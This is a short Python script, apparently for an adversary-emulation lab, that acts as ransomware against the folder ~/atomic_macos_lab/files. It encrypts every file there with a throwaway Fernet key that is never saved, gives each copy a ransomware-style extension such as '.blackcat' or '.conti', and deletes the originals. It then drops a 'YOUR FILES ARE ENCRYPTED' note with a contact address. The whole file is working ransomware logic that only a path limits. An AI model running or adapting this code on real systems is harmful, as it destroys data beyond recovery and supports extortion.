from pathlib import Path
from concurrent.futures import ThreadPoolExecutor
from cryptography.fernet import Fernet
import os
import time
import random

TARGET = Path.home() / "atomic_macos_lab" / "files"

key = Fernet.generate_key()
cipher = Fernet(key)

extensions = [".locked", ".encrypted", ".blackcat", ".conti"]

def encrypt_file(file):
    try:
        data = file.read_bytes()

        encrypted = cipher.encrypt(data)

        ext = random.choice(extensions)

        new_file = str(file) + ext

        with open(new_file, "wb") as f:
            f.write(encrypted)

        os.remove(file)

        print(f"[+] Encrypted {file}")

    except Exception as e:
        print(e)

files = [x for x in TARGET.glob("*") if x.is_file()]

start = time.time()

with ThreadPoolExecutor(max_workers=20) as executor:
    executor.map(encrypt_file, files)

note = TARGET / "RECOVER_FILES.txt"

note.write_text("""
YOUR FILES ARE ENCRYPTED

Contact us:
blackcat_support@proton.me
""")

print(f"Completed in {time.time()-start:.2f}s")
